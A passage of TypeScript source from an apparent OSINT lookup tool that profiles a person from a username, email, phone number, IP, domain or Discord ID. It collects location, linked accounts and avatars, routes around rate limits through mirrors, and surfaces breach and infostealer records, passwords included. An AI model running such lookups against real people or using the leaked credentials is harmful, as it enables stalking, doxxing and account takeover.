            { label: "Comments", url: `https://reddit.com/user/${encodeURIComponent(q)}/comments/` },
          ],
          tags: ["account confirmed"],
        };
      } catch { /* next host */ }
    }
    return {
      id: uid(), title: "Reddit", source: "archive + relay", status: "warn",
      rows: [{ k: "archive", v: "no trace" }, { k: "relays", v: "refused or account absent" }],
      links: [
        { label: "Profile", url: `https://reddit.com/user/${encodeURIComponent(q)}` },
        { label: "Post search", url: `https://www.reddit.com/search/?q=%22${encodeURIComponent(q)}%22` },
      ],
    };
  };
}

async function robloxLookup(q: string): Promise<ModuleResult> {
  let hit: { id: number; name: string; displayName: string } | null = null;
  let via = "live";
  const searchUrl = `https://users.roblox.com/v1/users/search?keyword=${encodeURIComponent(q)}&limit=10`;
  const pick = (arr: any[]) => (arr ?? []).find((u) => String(u.name).toLowerCase() === q.toLowerCase()) ?? null;
  const noMatch = (): ModuleResult => ({ id: uid(), title: "Roblox", source: via, status: "warn", rows: [{ k: "account", v: "no exact match" }], links: [{ label: "Search", url: `https://www.roblox.com/search/users?keyword=${encodeURIComponent(q)}` }] });

  /* 1 — fast mirror resolve; a 429 here just falls through to the reader routes */
  try {
    const j = await jfetch("https://users.roproxy.com/v1/usernames/users", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ usernames: [q], excludeBannedUsers: false }),
    }, 4500);
    hit = j.data?.[0] ?? null;
    via = "live mirror";
    if (!hit) return noMatch();
  } catch {
    /* 2 — official search through the raced read routes (reader-first, cached) */
    try {
      const j = await relayedJson(searchUrl, 8000);
      hit = pick(j.data);
      via = "live relay";
      if (!hit) return noMatch();
    } catch {
      return {
        id: uid(), title: "Roblox", source: "routes exhausted", status: "err",
        rows: [
          { k: "status", v: "every route refused this pass" },
          { k: "cause", v: "mirror rate-limit or a shield blocking the read routes" },
          { k: "next", v: "re-run in a moment — successful reads are cached for 10 min" },
        ],
        links: [
          { label: "Open profile", url: `https://www.roblox.com/search/users?keyword=${encodeURIComponent(q)}` },
          { label: "Rolimon's", url: `https://www.rolimons.com/search?q=${encodeURIComponent(q)}` },
        ],
      };
    }
  }

  /* details + headshot + social counts, all best-effort and cached */
  const id = hit.id;
  const [details, thumb, followers, friends] = await Promise.allSettled([
    relayedJson(`https://users.roblox.com/v1/users/${id}`, 8000),
    relayedJson(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${id}&size=420x420&format=Png&isCircular=false`, 8000),
    jfetch(`https://friends.roproxy.com/v1/users/${id}/followers/count`, undefined, 3500),
    jfetch(`https://friends.roproxy.com/v1/users/${id}/friends/count`, undefined, 3500),
  ]);
  const extra: Row[] = [];
  if (details.status === "fulfilled") {
    const d = details.value;
    extra.push({ k: "created", v: String(d.created).slice(0, 10), mono: true });
    extra.push({ k: "banned", v: String(d.isBanned) });
    if (d.description) extra.push({ k: "about", v: String(d.description).slice(0, 110) });
  }
  if (followers.status === "fulfilled") extra.push({ k: "followers", v: Number(followers.value.count ?? 0).toLocaleString(), mono: true });
  if (friends.status === "fulfilled") extra.push({ k: "friends", v: Number(friends.value.count ?? 0).toLocaleString(), mono: true });
  const headshot = thumb.status === "fulfilled" ? (thumb.value.data?.[0]?.imageUrl ?? "") : "";

  return {
    id: uid(), title: "Roblox", source: via, status: "ok", conf: 97,
    rows: [{ k: "id", v: String(id), mono: true }, { k: "display", v: hit.displayName }, ...extra],
    images: headshot ? [{ label: "headshot", url: headshot }] : [],
    links: [
      { label: "Profile", url: `https://www.roblox.com/users/${id}/profile` },
      ...(headshot ? [{ label: "Avatar PNG", url: headshot }] : []),
      { label: "Rolimon's", url: `https://www.rolimons.com/player/${id}` },
    ],
    tags: ["account confirmed"],
  };
}

function gravatarMod(email: string): Mod {
  return async () => {
    const hash = md5(email.trim().toLowerCase());
    const found = await probeImage(`https://www.gravatar.com/avatar/${hash}?d=404&s=80`);

    /* public profile JSON — display name + city when the account published it */
    let extra: Row[] = [];
    try {
      const j = await jfetch(`https://en.gravatar.com/${hash}.json`, undefined, 5500);
      const e = Array.isArray(j?.entry) ? j.entry[0] : null;
      if (e) {
        if (e.displayName) extra.push({ k: "display name", v: String(e.displayName) });
        const loc = e.current_location || e.location;
        if (loc) extra.push({ k: "city / location", v: String(loc) });
        if (Array.isArray(e.jobs) && e.jobs[0]?.title) extra.push({ k: "work", v: String(e.jobs[0].title).slice(0, 90) });
        if (Array.isArray(e.accounts) && e.accounts.length) {
          extra.push({ k: "linked", v: e.accounts.slice(0, 6).map((a: any) => a.shortname || a.url).filter(Boolean).join(", ").slice(0, 140) });
        }
      }
    } catch { /* profile not published — probe result stands */ }

    return {
      id: uid(), title: "Avatar anchor", source: "avatar registry",
      status: found || extra.length ? "ok" : "warn", conf: found ? 99 : undefined,
      rows: [
        { k: "md5", v: hash, mono: true },
        { k: "avatar", v: found ? "registered — image live" : "no avatar on record" },
        ...extra,
      ],
      images: found ? [{ label: "gravatar", url: `https://www.gravatar.com/avatar/${hash}?s=400` }] : [],
      links: [
        { label: "Profile JSON", url: `https://en.gravatar.com/${hash}.json` },
        ...(found ? [{ label: "Avatar", url: `https://www.gravatar.com/avatar/${hash}?s=400` }] : []),
      ],
      tags: found ? ["identity anchor"] : [],
    };
  };
}

const DISPOSABLE = ["mailinator.com", "guerrillamail.com", "10minutemail.com", "tempmail.com", "temp-mail.org", "yopmail.com", "throwawaymail.com", "sharklasers.com", "getnada.com", "trashmail.com", "dispostable.com", "maildrop.cc"];
const PROVIDERS: Record<string, string> = {
  "gmail.com": "Google", "googlemail.com": "Google", "outlook.com": "Microsoft", "hotmail.com": "Microsoft",
  "live.com": "Microsoft", "yahoo.com": "Yahoo", "proton.me": "Proton", "protonmail.com": "Proton",
  "icloud.com": "Apple", "me.com": "Apple", "aol.com": "AOL", "gmx.com": "GMX", "mail.ru": "Mail.ru", "yandex.ru": "Yandex",
};

function emailCoreMod(email: string): Mod {
  return async () => {
    const [local, domain] = email.split("@");
    const rows: Row[] = [
      { k: "syntax", v: RE_EMAIL.test(email) ? "RFC-shaped · valid" : "malformed", mono: true },
      { k: "provider", v: PROVIDERS[domain] ?? "custom / self-hosted" },
      { k: "disposable", v: DISPOSABLE.includes(domain) ? "YES — burn address" : "no match in burn list" },
      { k: "role account", v: /^(admin|info|support|sales|contact|help|billing|abuse|postmaster|webmaster)$/i.test(local) ? "yes" : "no" },
    ];
    let mx: string[] = [];
    try { mx = await dns(domain, "MX"); } catch { /* offline */ }
    if (mx.length) rows.push({ k: "mx", v: mx.slice(0, 2).join("  ·  "), mono: true });
    else rows.push({ k: "mx", v: "no MX resolved — cannot receive mail" });
    const deliverable = mx.length > 0 && !DISPOSABLE.includes(domain);
    return {
      id: uid(), title: "Address anatomy", source: "resolver",
      status: deliverable ? "ok" : "warn", conf: deliverable ? 90 : 45,
      rows, tags: deliverable ? ["mail-capable domain"] : ["delivery risk"],
    };
  };
}

function emailPivotMod(email: string): ModuleResult {
  const e = encodeURIComponent;
  return {
    id: uid(), title: "Exposure pivots", source: "external", status: "ok",
    rows: [
      { k: "breach corpora", v: "ArchiveHunt · IntelX · DeHashed" },
      { k: "account probing", v: "Epieos (Google / Skype / Spotify)" },
    ],
    links: [
      { label: "Epieos", url: `https://epieos.com/?q=${e(email)}&t=email` },
      { label: "IntelX", url: `https://intelx.io/?s=${e(email)}` },
      { label: "DeHashed", url: `https://dehashed.com/search?query=${e(email)}` },
      { label: "Reputation", url: `https://emailrep.io/${e(email)}` },
      { label: "Google", url: `https://www.google.com/search?q=%22${e(email)}%22` },
    ],
  };
}

/* ------------------------------ phone lookup ------------------------------ */

const PHONE_TYPE_LABELS: Record<string, string> = {
  mobile: "Mobile", fixed_line: "Fixed line", fixed_line_or_mobile: "Fixed line or mobile",
  toll_free: "Toll-free", premium_rate: "Premium rate", shared_cost: "Shared cost",
  voip: "VoIP", personal_number: "Personal number", pager: "Pager", uan: "UAN",
  voicemail: "Voicemail", unknown: "Unknown",
};

function regionName(country: string | undefined): string {
  if (!country) return "";
  try {
    return new Intl.DisplayNames(["en"], { type: "region" }).of(country) ?? country;
  } catch { return country; }
}

/** Offline numbering-plan intel: validity, line type, region and formats. No network. */
function phoneIntelMod(raw: string): Mod {
  return async () => {
    const localeCountry = typeof navigator !== "undefined" && /^[A-Za-z]{2}$/.test(navigator.language.slice(-2))
      ? (navigator.language.slice(-2).toUpperCase() as CountryCode)
      : undefined;
    const parsed = parsePhoneNumberFromString(raw, localeCountry ? { defaultCountry: localeCountry } : undefined)
      ?? parsePhoneNumberFromString(raw);
    if (!parsed || !parsed.isValid()) {
      return {
        id: uid(), title: "Number intel", source: "libphonenumber", status: "warn",
        rows: [
          { k: "input", v: raw, mono: true },
          { k: "status", v: parsed ? "does not match a valid number in its numbering plan" : "could not parse a phone number from this input" },
        ],
        note: "Offline numbering-plan metadata (libphonenumber). Nothing is sent anywhere in this check.",
      };
    }
    const type = parsed.getType();
    const region = regionName(parsed.country);
    return {
      id: uid(), title: "Number intel", source: "libphonenumber", status: "ok",
      rows: [
        { k: "status", v: "valid for its numbering plan" },
        { k: "line type", v: (type && PHONE_TYPE_LABELS[type]) || "Unknown" },
        { k: "country", v: region ? `${region} (+${parsed.countryCallingCode})` : `+${parsed.countryCallingCode}` },
        { k: "E.164", v: `+${parsed.countryCallingCode}${parsed.nationalNumber}`, mono: true },
        { k: "international", v: parsed.formatInternational(), mono: true },
        { k: "national", v: parsed.formatNational(), mono: true },
      ],
      note: "Offline numbering-plan metadata (libphonenumber). Nothing is sent anywhere in this check — carrier and subscriber identity are not part of this data.",
    };
  };
}

/** Public hand-offs for a number: profile search pages the operator opens themselves. */
function phonePivotMod(raw: string): ModuleResult {
  const e = encodeURIComponent;
  const digits = raw.replace(/\D/g, "");
  const quoted = `"${raw.trim()}"`;
  return {
    id: uid(), title: "Number pivots", source: "external", status: "ok",
    rows: [
      { k: "hand-offs", v: "public profile and mention search pages" },
      { k: "contact", v: "links open for the operator only — nothing is sent to the number" },
    ],
    links: [
      ...(digits.length >= 7 ? [{ label: "WhatsApp", url: `https://wa.me/${digits}` }] : []),
      { label: "Facebook", url: `https://www.facebook.com/search/people/?q=${e(raw.trim())}` },
      { label: "X", url: `https://x.com/search?q=${e(quoted)}&f=live` },
      { label: "Google", url: `https://www.google.com/search?q=${e(quoted)}` },
    ],
  };
}

function evidenceLabel(key: string, prefix = ""): string {
  const canonical: Record<string, string> = {
    username: "Username", handle: "Username", login: "Username", usernames: "Usernames",
    display_name: "Display name", global_name: "Display name", email: "Email", email_address: "Email",
    password: "Password", passwd: "Password", pwd: "Password", domain: "Domain",
    user_id: "User ID", account_id: "Account ID", created_at: "Created", created: "Created",
    first_seen: "First seen", last_seen: "Last seen", url: "URL", profile_url: "Profile URL",
  };
  const normalized = key.toLowerCase().replace(/[ -]/g, "_");
  const label = canonical[normalized] ?? key.replace(/([a-z])([A-Z])/g, "$1 $2").replace(/[_-]+/g, " ").replace(/\b\w/g, (letter) => letter.toUpperCase());
  return prefix ? `${prefix} · ${label}` : label;
}

function evidenceFields(value: unknown, sourceName?: string, expandObjectArrays = false, rootLabel = ""): Array<{ label: string; value: string }> {
  const fields: Array<{ label: string; value: string }> = [];
  const seen = new Set<string>();
  const add = (label: string, raw: unknown) => {
    if (raw === null || raw === undefined || raw === "") return;
    const display = Array.isArray(raw)
      ? raw.map((item) => typeof item === "object" && item !== null ? "" : String(item)).filter(Boolean).slice(0, 12).join(" · ") || `${raw.length} entries`
      : typeof raw === "string" || typeof raw === "number" || typeof raw === "boolean"
        ? String(raw)
        : "";
    if (!display) return;
    const fingerprint = `${label.toLowerCase()}\u0000${display.trim().toLowerCase()}`;
    if (seen.has(fingerprint)) return;
    seen.add(fingerprint);
    fields.push({ label, value: display });
  };
  const walk = (record: unknown, prefix = "", depth = 0) => {
    if (Array.isArray(record)) {
      if (expandObjectArrays && depth < 2 && record.some((item) => item && typeof item === "object")) {
        record.slice(0, 12).forEach((item, index) => {
          const itemLabel = `${prefix || "Record"} ${index + 1}`;
          if (item && typeof item === "object" && !Array.isArray(item)) walk(item, itemLabel, depth + 1);
          else add(itemLabel, item);
        });
        if (record.length > 12) add(`${prefix || "Record"} omitted`, `${record.length - 12} additional entries`);
      } else add(prefix || "Record", record);
      return;
    }
    if (!record || typeof record !== "object") {
      add(prefix || "Record", record);
      return;
    }
    for (const [key, child] of Object.entries(record as Record<string, unknown>)) {
      const lower = key.toLowerCase();
      const provenance = /^(?:source|source_name|origin|breach)$/.test(lower);
      if (sourceName && provenance) continue;
      if (child === null || child === undefined || child === "") continue;
      const label = evidenceLabel(key, prefix);
      if (child && typeof child === "object" && !Array.isArray(child) && depth < 2) {
        walk(child, label, depth + 1);
      } else if (expandObjectArrays && Array.isArray(child) && depth < 2 && child.some((item) => item && typeof item === "object")) {
        child.slice(0, 12).forEach((item, index) => {
          const itemLabel = `${label} ${index + 1}`;
          if (item && typeof item === "object" && !Array.isArray(item)) walk(item, itemLabel, depth + 1);
          else add(itemLabel, item);
        });
        if (child.length > 12) add(`${label} omitted`, `${child.length - 12} additional entries`);
      } else {
        add(label, child);
      }
      if (fields.length >= 80) return;
    }
  };
  if (typeof value === "string") {
    try { walk(JSON.parse(value), rootLabel); } catch { add(rootLabel || "Record", value); }
  } else walk(value, rootLabel);
  const priority = (label: string) => {
    const key = label.toLowerCase();
    if (key === "username") return 0;
    if (key === "display name" || key === "name") return 1;
    if (key === "email") return 2;
    if (key === "password") return 3;
    if (key === "domain") return 4;
    if (/created|seen|date/.test(key)) return 5;
    return 6;
  };
  return fields.sort((a, b) => priority(a.label) - priority(b.label) || a.label.localeCompare(b.label));
}

/* Account-shaped hits (platform, name, bio, profile link) surface as their
 * own cards instead of being buried in generic field rows. Detection is
 * conservative: credential-bearing rows never qualify — stolen passwords stay
 * in the stealer/breach sections where they belong. */
const ACCOUNT_IDENTITY = /^(?:name|display name|full name|username|handle|screen name|nickname)$/i;
const ACCOUNT_NAME = /^(?:name|display name|full name)$/i;
const ACCOUNT_HANDLE = /^(?:username|handle|screen name)$/i;
const ACCOUNT_BIO = /^(?:bio|about|about me|description|headline|tagline|summary)$/i;
const ACCOUNT_URL = /^(?:url|profile url|profile link|link|website|homepage|uri)$/i;
const ACCOUNT_PLATFORM = /^(?:platform|site|network|service|provider|app)$/i;
const ACCOUNT_CREDENTIAL = /pass(?:word|wd)?|pwd|hash|cookie|token|secret|credential|session/i;
const ACCOUNT_CONTAINER = /platform|account|social|link|profile/i;

/** Leaf label after any nesting prefix ("Profile · Username" → "Username"). */
const leafLabel = (label: string): string => label.split("·").pop()!.trim();

function accountFrom(item: unknown, platformFallback: string, sourceName: string, loose: boolean) {
  if (!item || typeof item !== "object" || Array.isArray(item)) return null;
  const fields = evidenceFields(item, sourceName);
  const has = (re: RegExp) => fields.some((field) => re.test(leafLabel(field.label)));
  const identity = has(ACCOUNT_IDENTITY);
  const bio = has(ACCOUNT_BIO);
  const url = has(ACCOUNT_URL);
  if (has(ACCOUNT_CREDENTIAL)) return null;
  const platformField = fields.find((field) => ACCOUNT_PLATFORM.test(leafLabel(field.label)));
  const qualifies = loose
    ? url || (identity && bio)
    : identity && (bio || (url && (has(ACCOUNT_HANDLE) || !!platformField)));
  if (!qualifies) return null;
  const platform = (platformField?.value || platformFallback || "Account").slice(0, 60);
  // The platform is the card heading — do not repeat it as a row.
  const rows = platformField ? fields.filter((field) => field !== platformField) : fields;
  const rank = (label: string) => {
    const leaf = leafLabel(label).toLowerCase();
    if (leaf === "name" || leaf === "display name" || leaf === "full name") return 0;
    if (ACCOUNT_HANDLE.test(leaf)) return 1;
    if (ACCOUNT_BIO.test(leaf)) return 2;
    if (ACCOUNT_URL.test(leaf)) return 3;
    return 4;
  };
  const ordered = [...rows].sort((a, b) => rank(a.label) - rank(b.label));
  const name = ordered.find((field) => ACCOUNT_NAME.test(leafLabel(field.label)))?.value
    ?? ordered.find((field) => ACCOUNT_HANDLE.test(leafLabel(field.label)))?.value
    ?? "";
  return { platform, name, fields: ordered };
}

function kryptoniteEvidence(data: Awaited<ReturnType<typeof kryptoniteLookup>>, module: IntelZModule): IntelZEvidence {
  const expandObjectArrays = module === "discord";
  const extras = data.extras ?? [];
  const accounts: IntelZEvidence["accounts"] = [];
  const accountIndex = new Map<string, number>();
  const addAccount = (candidate: ReturnType<typeof accountFrom>) => {
    if (!candidate) return;
    const profileUrl = candidate.fields.find((field) => ACCOUNT_URL.test(leafLabel(field.label)))?.value ?? "";
    const key = `${candidate.platform.toLowerCase()} ${(candidate.name || profileUrl).toLowerCase()}`;
    const existing = accountIndex.get(key);
    if (existing === undefined) {
      accountIndex.set(key, accounts.length);
      accounts.push(candidate);
    } else if (candidate.fields.length > accounts[existing].fields.length) {
      accounts[existing] = candidate; // same account, richer description wins
    }
  };
  // 1) Corpus records that describe an account — the record itself stays in
  //    its source group, so the sectioned evidence below remains complete.
  for (const group of data.groups ?? []) {
    for (const record of group.records) addAccount(accountFrom(record, group.name, group.name, false));
  }
  // 2) Module extras that ARE account lists (platforms, social, profile links).
  //    Fully-consumed extras leave Profile details so nothing renders twice.
  const consumedExtras = new Set<number>();
  extras.forEach((extra, extraIndex) => {
    if (!ACCOUNT_CONTAINER.test(extra.name)) return;
    const items = Array.isArray(extra.value) ? extra.value : [extra.value];
    const objectItems = items.filter((item) => item && typeof item === "object" && !Array.isArray(item));
    if (!objectItems.length) return;
    let qualified = 0;
    for (const item of objectItems) {
      const candidate = accountFrom(item, extra.name, extra.name, true);
      if (candidate) { addAccount(candidate); qualified += 1; }
    }
    if (qualified === objectItems.length) consumedExtras.add(extraIndex);
  });
  return {
    profiles: extras.filter((_, index) => !consumedExtras.has(index))
      .map((extra) => ({ name: extra.name, fields: evidenceFields(extra.value, undefined, expandObjectArrays, expandObjectArrays ? evidenceLabel(extra.name) : "") }))
      .filter((profile) => profile.fields.length > 0),
    accounts,
    groups: (data.groups ?? []).map((group) => ({
      name: group.name,
      count: group.count ?? group.records.length,
      returned: group.records.length,
      records: group.records.map((record) => ({ fields: evidenceFields(record, group.name, expandObjectArrays) })),
    })),
  };
}

function kryptoniteModuleMod(query: string, module: IntelZModule, label?: string): Mod {
  const title = `ArchiveHunt · ${label ?? `${module[0].toUpperCase()}${module.slice(1)}`}`;
  return async () => {
    try {
      const data = await kryptoniteLookup(DEFAULT_KRYPTONITE_PROXY, module, query);
      const rows = data.result.rows.map(({ k, v, mono }) => ({ k, v, ...(mono ? { mono } : {}) }));
      // Every ArchiveHunt module renders through the sectioned evidence card:
      // profile details plus source-grouped records, never raw JSON in rows/list.
      return {
        id: uid(), title, source: "ArchiveHunt", status: data.result.status,
        rows, list: [], note: data.result.note, tags: data.result.tags,
        kryptoniteEvidence: kryptoniteEvidence(data, module),
      };
    } catch (error) {
      return { id: uid(), title, source: "ArchiveHunt", status: "err",
        rows: [{ k: "status", v: error instanceof Error ? error.message : "ArchiveHunt lookup failed." }] };
    }
  };
}

function kryptoniteEmailMod(email: string): Mod {
  return kryptoniteModuleMod(email, "email");
}

export async function tiktokRelay(handle: string): Promise<ModuleResult | null> {
  try {
    const j = await jfetch(`https://tikwm.com/api/user/info?uniqueId=${encodeURIComponent(handle)}`, undefined, 7000);
    const u = j?.data?.user;
    const st = j?.data?.stats;
    if (!u) return null;
    return {
      id: uid(), title: "Profile", source: "relay", status: "ok", conf: 96,
      rows: [
        { k: "nickname", v: u.nickname ?? "—" },
        { k: "id", v: String(u.id ?? "—"), mono: true },
        { k: "verified", v: u.verified ? "yes" : "no" },
        { k: "followers", v: String(st?.followerCount ?? "—"), mono: true },
        { k: "hearts", v: String(st?.heartCount ?? "—"), mono: true },
        { k: "videos", v: String(st?.videoCount ?? "—"), mono: true },
        ...(u.signature ? [{ k: "bio", v: String(u.signature).slice(0, 110) }] : []),
      ],
      images: (u.avatarMedium || u.avatarLarger) ? [{ label: "avatar", url: String(u.avatarLarger ?? u.avatarMedium) }] : [],
      links: [
        { label: "Profile", url: `https://www.tiktok.com/@${u.uniqueId ?? handle}` },
        ...(u.avatarMedium ? [{ label: "Avatar", url: String(u.avatarMedium) }] : []),
      ],
      tags: ["live relay"],
    };
  } catch { return null; }
}

function ipClass(ip: string): string {
  const p = ip.split(".").map(Number);
  if (p[0] === 10 || (p[0] === 172 && p[1] >= 16 && p[1] <= 31) || (p[0] === 192 && p[1] === 168)) return "private (RFC1918)";
  if (p[0] === 127) return "loopback";
  if (p[0] === 100 && p[1] >= 64 && p[1] <= 127) return "CGNAT";
  if (p[0] >= 224 && p[0] <= 239) return "multicast";
  if (p[0] === 169 && p[1] === 254) return "link-local";
  return "public / routable";
}

function ipGeoMod(ip: string): Mod {
  return async () => {
    const cls = RE_IPV4.test(ip) ? ipClass(ip) : "ipv6";
    if (cls !== "public / routable" && cls !== "ipv6") {
      return {
        id: uid(), title: "Geo / network", source: "offline", status: "warn",
        rows: [{ k: "scope", v: cls }, { k: "note", v: "non-routable — geo not applicable" }],
      };
    }
    try {
      const j = await jfetch(`https://ipapi.co/${ip}/json/`);
      if (j.error) throw new Error(j.reason || "lookup refused");
      return {
        id: uid(), title: "Geo / network", source: "geo index", status: "ok", conf: 88,
        rows: [
          { k: "location", v: [j.city, j.region, j.country_name].filter(Boolean).join(", ") || "—" },
          { k: "coordinates", v: `${j.latitude}, ${j.longitude}`, mono: true },
          { k: "asn", v: `${j.asn ?? "—"} · ${j.org ?? "—"}`, mono: true },
          { k: "timezone", v: `${j.timezone ?? "—"} (UTC${j.utc_offset ?? ""})`, mono: true },
          ...(j.postal ? [{ k: "postal", v: String(j.postal), mono: true }] : []),
          { k: "scope", v: cls },
        ],
        links: [
          { label: "Map", url: `https://www.openstreetmap.org/?mlat=${j.latitude}&mlon=${j.longitude}#map=12/${j.latitude}/${j.longitude}` },
          { label: "BGP", url: `https://bgp.he.net/${j.asn}` },
        ],
      };
    } catch {
      /* fallback relay: ipwho.is */
      try {
        const j = await jfetch(`https://ipwho.is/${ip}`, undefined, 8000);
        if (j.success === false) throw new Error("refused");
        return {
          id: uid(), title: "Geo / network", source: "geo relay", status: "ok", conf: 84,
          rows: [
            { k: "location", v: [j.city, j.region, j.country].filter(Boolean).join(", ") || "—" },
            { k: "coordinates", v: `${j.latitude}, ${j.longitude}`, mono: true },
            { k: "asn", v: `${j.connection?.asn ?? "—"} · ${j.connection?.org ?? j.connection?.isp ?? "—"}`, mono: true },
            { k: "timezone", v: `${j.timezone?.id ?? "—"} (UTC${j.timezone?.utc ?? ""})`, mono: true },
            { k: "scope", v: cls },
          ],
          links: [
            { label: "Map", url: `https://www.openstreetmap.org/?mlat=${j.latitude}&mlon=${j.longitude}#map=12/${j.latitude}/${j.longitude}` },
            { label: "BGP", url: `https://bgp.he.net/AS${j.connection?.asn}` },
          ],
        };
      } catch {
        return {
          id: uid(), title: "Geo / network", source: "geo relays", status: "err",
          rows: [{ k: "scope", v: cls }, { k: "status", v: "both geo relays refused" }],
          links: [{ label: "ipinfo", url: `https://ipinfo.io/${ip}` }],
        };
      }
    }
  };
}

function ipPtrMod(ip: string): Mod {
  return async () => {
    try {
      const rev = RE_IPV4.test(ip)
        ? ip.split(".").reverse().join(".") + ".in-addr.arpa"
        : ip.split("").reverse().join("").split("").join(".").replace(/:/g, "") + ".ip6.arpa";
      const ptr = await dns(rev, "PTR");
      return {
        id: uid(), title: "Reverse DNS", source: "resolver", status: ptr.length ? "ok" : "warn",
        rows: ptr.length ? ptr.slice(0, 4).map((v, i) => ({ k: `ptr ${i + 1}`, v, mono: true })) : [{ k: "ptr", v: "no reverse record" }],
      };
    } catch {
      return { id: uid(), title: "Reverse DNS", source: "resolver", status: "err", rows: [{ k: "status", v: "resolver unreachable" }] };
    }
  };
}

function repPivotMod(q: string, kind: "ip" | "domain"): ModuleResult {
  const e = encodeURIComponent;
  const links: PivotLink[] = kind === "ip"
    ? [
        { label: "Shodan", url: `https://www.shodan.io/host/${e(q)}` },
        { label: "Censys", url: `https://search.censys.io/hosts/${e(q)}` },
        { label: "AbuseIPDB", url: `https://www.abuseipdb.com/check/${e(q)}` },
        { label: "GreyNoise", url: `https://viz.greynoise.io/ip/${e(q)}` },
        { label: "VirusTotal", url: `https://www.virustotal.com/gui/ip-address/${e(q)}` },
        { label: "Spur", url: `https://spur.us/context/${e(q)}` },
      ]
    : [
        { label: "crt.sh", url: `https://crt.sh/?q=${e(q)}` },
        { label: "urlscan", url: `https://urlscan.io/domain/${e(q)}` },
        { label: "Wayback", url: `https://web.archive.org/web/*/${e(q)}*` },
        { label: "SecurityTrails", url: `https://securitytrails.com/domain/${e(q)}/dns` },
        { label: "VirusTotal", url: `https://www.virustotal.com/gui/domain/${e(q)}` },
        { label: "DNSlytics", url: `https://dnslytics.com/domain/${e(q)}` },
      ];
  return {
    id: uid(), title: "Reputation pivots", source: "external", status: "ok",
    rows: [{ k: "hand-off", v: `${links.length} passive intel surfaces` }], links,
  };
}

function rdapMod(domain: string): Mod {
  return async () => {
    try {
      const j = await jfetch(`https://rdap.org/domain/${domain}`, undefined, 11000);
      const ev = (n: string) => j.events?.find((x: any) => x.eventAction === n)?.eventDate?.slice(0, 10);
      const registrar = j.entities?.find((x: any) => x.roles?.includes("registrar"));
      const regName = registrar?.vcardArray?.[1]?.find((v: any[]) => v[0] === "fn")?.[3];
      const rows: Row[] = [
        { k: "registered", v: ev("registration") ?? "not published", mono: true },
        { k: "expires", v: ev("expiration") ?? "not published", mono: true },
        { k: "changed", v: ev("last changed") ?? "—", mono: true },
        { k: "registrar", v: regName ?? "not published" },
        { k: "status", v: (j.status ?? []).slice(0, 3).join(", ") || "—", mono: true },
      ];
      const ns = (j.nameservers ?? []).map((n: any) => String(n.ldhName).toLowerCase()).slice(0, 4);
      if (ns.length) rows.push({ k: "nameservers", v: ns.join("  "), mono: true });
      return { id: uid(), title: "Registration", source: "registry", status: "ok", conf: 99, rows, tags: ["registry record"] };
    } catch {
      return {
        id: uid(), title: "Registration", source: "registry", status: "err",
        rows: [{ k: "status", v: "registry unreachable / private TLD" }],
        links: [{ label: "Whois.com", url: `https://www.whois.com/whois/${domain}` }],
      };
    }
  };
}

function dnsMod(domain: string): Mod {
  return async () => {
    const types = ["A", "AAAA", "MX", "NS", "TXT"];
    const out: Row[] = [];
    let ok = 0;
    await Promise.all(types.map(async (t) => {
      try {
        const r = await dns(domain, t);
        if (r.length) { ok++; out.push({ k: t, v: r.slice(0, 3).join("  ·  ").slice(0, 160), mono: true }); }
      } catch { /* skip */ }
    }));
    out.sort((a, b) => types.indexOf(a.k) - types.indexOf(b.k));
    if (!out.length) out.push({ k: "records", v: "no answers — domain may be parked or dead" });
    return { id: uid(), title: "DNS surface", source: "resolver", status: ok ? "ok" : "warn", conf: ok ? 92 : 30, rows: out };
  };
}

export function snowflakeRows(idStr: string): Row[] | null {
  const clean = extractDiscordId(idStr);
  if (!clean) return null;
  try {
    const id = BigInt(clean);
    const ts = Number(id >> 22n) + DISCORD_EPOCH;
    return [
      { k: "created (UTC)", v: new Date(ts).toISOString().replace("T", " ").slice(0, 19), mono: true },
      { k: "unix ms", v: String(ts), mono: true },
      { k: "worker / process", v: `${Number((id & 0x3e0000n) >> 17n)} / ${Number((id & 0x1f000n) >> 12n)}`, mono: true },
      { k: "increment", v: String(Number(id & 0xfffn)), mono: true },
      { k: "account age", v: `${Math.max(0, Math.floor((Date.now() - ts) / 86400000))} days`, mono: true },
    ];
  } catch { return null; }
}

function snowflakeMod(id: string): Mod {
  return async () => {
    const rows = snowflakeRows(id);
    if (!rows) {
      return { id: uid(), title: "Snowflake decode", source: "offline", status: "err", rows: [{ k: "id", v: "not a valid Discord snowflake (17–20 digit ID, created 2015+)" }] };
    }
    return {
      id: uid(), title: "Snowflake decode", source: "offline", status: "ok", conf: 100, rows,
      links: [
        { label: "Discord Lookup", url: `https://discord.id/?prefill=${id}` },
        { label: "Avatar probe", url: `https://discordlookup.com/user/${id}` },
      ],
      tags: ["zero-contact"],
    };
  };
}

function inviteMod(raw: string): Mod {
  return async () => {
    const code = inviteCode(raw);
    if (!code) {
      return {
        id: uid(), title: "Invite intel", source: "offline", status: "err",
        rows: [{ k: "invite", v: "not a valid Discord invite — expected discord.gg/code" }],
      };
    }
    try {
      const j = await jfetch(`https://discord.com/api/v10/invites/${code}?with_counts=true&with_expiration=true`);
      const rows: Row[] = [
        { k: "server", v: j.guild?.name ?? "—" },
        { k: "server id", v: j.guild?.id ?? "—", mono: true },
        { k: "channel", v: `#${j.channel?.name ?? "—"}` },
        { k: "members", v: `${j.approximate_member_count ?? "?"} total · ${j.approximate_presence_count ?? "?"} online`, mono: true },
        { k: "vanity / boost", v: `tier ${j.guild?.premium_subscription_count ?? 0}`, mono: true },
      ];
      if (j.inviter) rows.push({ k: "inviter", v: `${j.inviter.username} (${j.inviter.id})`, mono: true });
      if (j.guild?.description) rows.push({ k: "description", v: String(j.guild.description).slice(0, 120) });
      if (j.expires_at) rows.push({ k: "expires", v: String(j.expires_at).slice(0, 10), mono: true });
      return {
        id: uid(), title: "Invite intel", source: "live", status: "ok", conf: 99, rows,
        links: [{ label: "Invite", url: `https://discord.gg/${code}` }],
        tags: ["live invite"],
      };
    } catch {
      return {
        id: uid(), title: "Invite intel", source: "live", status: "warn",
        rows: [{ k: "code", v: code, mono: true }, { k: "status", v: "unknown / expired invite" }],
      };
    }
  };
}

function cryptoMod(addr: string): Mod {
  return async () => {
    const chain = RE_ETH.test(addr) ? "eth" : RE_BTC.test(addr) ? "btc" : "ltc";
    const names: Record<string, string> = { eth: "Ethereum", btc: "Bitcoin", ltc: "Litecoin" };
    const rows: Row[] = [
      { k: "chain", v: names[chain] },
      { k: "format", v: "checksum shape valid", mono: true },
